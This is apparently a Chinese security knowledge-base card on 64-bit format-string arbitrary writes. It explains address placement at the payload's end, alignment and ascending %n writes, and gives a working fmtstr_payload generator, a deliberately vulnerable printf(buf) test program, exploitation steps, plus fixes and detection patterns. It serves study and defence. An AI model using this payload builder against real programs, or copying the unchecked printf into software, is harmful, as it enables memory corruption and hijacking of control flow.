---
id: binary-pwn-format-string-64bit-address-appended-align-ascending-write
title: 64 位格式化字符串任意写 payload 布局：目标地址后置避开 \x00 截断、16 字节对齐后追加、按目标值升序写
type: scenario
domain: binary
path: binary/pwn/format-string
technique: fmtstr-64bit-address-appended-align-ascending-write
tags:
- pwn
- format-string
- amd64
- arbitrary-write
- fmtstr-payload
- alignment
- hhn
- hn
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1224
  verified_at: '2026-12-14T06:44:32+08:00'
  notes: 已对照原文全文与7张图核对：图01-04为32位byte/short/int（偏移13/9/9，%13$hhn、%9$hn、%5c%9$n，want3=0x804c02c写成0x5）；图05-07为64位int/short/byte（偏移8/10/14，addr=0x404044，want3均写成0x5），64位payload可见16字节对齐填充+尾部地址块（0x404044/0x404046/0x404048等）与按目标字节值升序（七个0后写5，%14$hhn…%20$hhn%5c%21$hhn），与卡片所述地址后置、16字节对齐、升序写完全一致；卡片PoC的fmtstr_payload改造（part收集+排序、size取part[i][0]、align=0x10-(len&0xf)、地址join追加）逐行与原文一致。原文挑战部分（非栈上格式化、循环计数改0xffff变负、one_gadget）按同链merge进既有limited-nonstack卡，其配图为未落盘外链，跳过合理。无比赛名（原文挑战名未写入卡片）、无source字段、无受影响版本。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-64bit-address-appended-align-ascending-write/
draft: false
kb_aliases:
- 64 位格式化字符串写入
- fmtstr_payload 64 位改造
- 地址放格式串末尾
- 格式化字符串地址对齐
- 升序排序写 %n
- 64 位 %hhn %hn 写
---

## 一句话结论

64 位格式化字符串任意写不能照搬 32 位"地址在前、按序写"的构造：目标地址含 `\x00`，放在格式串前部会被 printf/输入函数截断，必须放到格式串末尾；追加地址前要先做 16 字节对齐，让地址与参数槽对齐；一次写多个目标/多个字节时按目标值升序排序，因为 `%c` 宽度不能为负、打印计数只能单调增加（32 位下尚可用负数/回绕回退，64 位下该方式失效）。

## 原理

- **`\x00` 截断**：64 位地址字节通常含 `\x00`。printf 解析格式串遇到 NUL 即停止，scanf/fgets 等输入函数读到 NUL 也会提前截断；因此地址不能放在格式符之前，只能放在整条格式串的末尾，作为"数据"被后续 `%k$n` 位置参数引用。
- **对齐**：追加的地址要正好落在 printf 的第 k 个参数槽上才能被 `%k$n` 取到；64 位每个参数槽 8 字节，地址块起点需按 16 字节对齐。构造时先按 `align = 0x10 - (len(payload) & 0xf)` 补 `a`，再拼接所有 `pack(addr+i)`。
- **升序写入**：`%n` 系列写入的是"到目前为止已输出字符数"。同一条格式串内多个写入目标的计数只能增加：若先写大值（如 8）再写小值（如 5），`%{}c` 无法用负宽度把计数降回去。32 位下原实现可用负数/int 回绕勉强处理，64 位下失效（原文实测），因此把 (目标值, 地址) 对按目标值升序排序，小的先写、大的后写。
- **粒度配置**：按写入宽度拆地址槽——byte：64 位 8 个槽、地址步长 1、`%hhn`；short：4 个槽、步长 2、`%hn`；int：2 个槽、步长 4、`%n`。地址用 `pack(where+i)` 按步长递增。
- **计数推进**：每项先 `%{to_add}c` 把计数推到目标值（`to_add = size[i] - (numbwritten & mask)`，必要时按 `mask+1` 回绕），再 `%{offset+i}${fmt}n` 写入对应槽，最后更新 numbwritten 与参数序号。

## 触发条件

- 64 位程序存在 `printf(用户输入)` 格式化字符串漏洞，需要向一个或多个地址写任意值（GOT/hook/返回地址等）。
- 攻击者能控制格式串且输入不被 `\x00` 提前截断（`read`/`fgets` 优于 `scanf("%s")`；目标地址后置正是为规避该限制）。
- 已知目标地址与格式串在栈上的参数偏移（可用 `%p` 扫描或 pwngdb 的 `fmtarg` 计算）。

## 利用步骤

1. 用 gdb/pwngdb 确定格式串缓冲区对应第几个参数（如 32 位 13、64 位 14），以及每次输入的长度上限。
2. 按写入粒度把目标值拆成 (值, 地址) 列表，按值升序排序；同一目标的多字节按地址步长拆槽。
3. 生成格式串：逐项 `%{to_add}c` + `%{offset+i}${fmt}n`，累计已打印字符数。
4. 计算 `align = 0x10 - (len(payload) & 0xf)`，补 `a` 对齐后，把全部 `pack(addr+i)` 追加到末尾。
5. 发送并在 gdb 中检查目标内存是否等于期望值；不成功时先核对参数偏移与对齐。

## PoC

文章修改后的 `fmtstr_payload`（核心逻辑，支持 32/64 位与 byte/short/int）：

```python
def fmtstr_payload(offset, writes, numbwritten=0, write_size='byte'):
    config = {
        32: {'byte': (4, 1, 0xFF, 'hh', 8), 'short': (2, 2, 0xFFFF, 'h', 16),
             'int': (1, 4, 0xFFFFFFFF, '', 32)},
        64: {'byte': (8, 1, 0xFF, 'hh', 8), 'short': (4, 2, 0xFFFF, 'h', 16),
             'int': (2, 4, 0xFFFFFFFF, '', 32)},
    }
    number, step, mask, formatz, decalage = config[context.bits][write_size]

    payload = ""
    fmtCount = 0
    part = []
    for where, what in writes.items():
        for i in range(0, number * step, step):
            part.append((what & mask, pack(where + i)))
            what >>= decalage
    part.sort(key=lambda tup: tup[0])          # 目标值升序

    size = [part[i][0] for i in range(number)]
    for i in range(number):
        if numbwritten & mask <= size[i]:
            to_add = size[i] - (numbwritten & mask)
        else:
            to_add = (size[i] | (mask + 1)) - (numbwritten & mask)
        if to_add != 0:
            payload += "%{}c".format(to_add)
        payload += "%{}${}n".format(offset + fmtCount, formatz)
        numbwritten += to_add
        fmtCount += 1

    align = 0x10 - (len(payload) & 0xf)        # 地址前对齐
    payload += align * 'a'
    payload += ''.join(x[1] for x in part)     # 地址后置
    return payload
```

测试程序与调用（原文）：

```c
int want3 = 0x80408050;   /* 32 位示例地址；64 位为 0x404044 等 */
int main() { char buf[1000]; printf("%p\n", &want3);
  for (int i = 0; i < 10; i++) { fgets(buf, sizeof(buf), stdin); printf(buf); } }
```

```python
context.arch = 'amd64'                     # 32 位改 i386
payload = fmtstr_payload(14, {addr: 0x5}, 0, 'byte')
```

原文在 32/64 位分别用 byte/short/int 三种粒度测试，目标变量均被写成 `0x5`（gdb 截图确认）。该实现不处理坏字符（如地址中 `\x00` 之外被输入函数截断的字符）。

## 变体与关联

- 需要 `%s` 读内存而非写时，同样把目标地址追加到格式串末尾成为参数槽，见 [[binary-pwn-format-string-sequential-leak-appended-target-address]]。
- 栈上小输入场景的地址后置与参数槽重叠写法见 [[binary-pwn-format-string-one-shot-stack-return-address-two-n-writes]]（地址放在缓冲区后部 `buf+0x20`）。
- 有限次非栈上格式化的多轮写法见 [[binary-pwn-format-string-limited-nonstack-loop-condition-byte-rop]]、[[binary-pwn-format-string-non-stack-fini-array-loop-write]]。
- 变体：若地址不含 `\x00` 且输入函数支持，可把地址放前部简化对齐；`%c` 计数接近 2^32 时需注意 `%n` 的 32 位回绕语义。

## 检测与防御

- 修复：`printf("%s", buf)`/`puts`；编译加 `-Wformat-security -Werror=format-security` 与 `-D_FORTIFY_SOURCE=2`。
- 加固：PIE + ASLR、Full RELRO、Canary、NX 作为纵深防御。
- 检测：输入中出现 `%<数字>c`、`%<数字>$hn`、`%<数字>$hhn` 与尾部大段非 ASCII 地址字节；进程输出异常长的填充字符或在 printf 内崩溃。
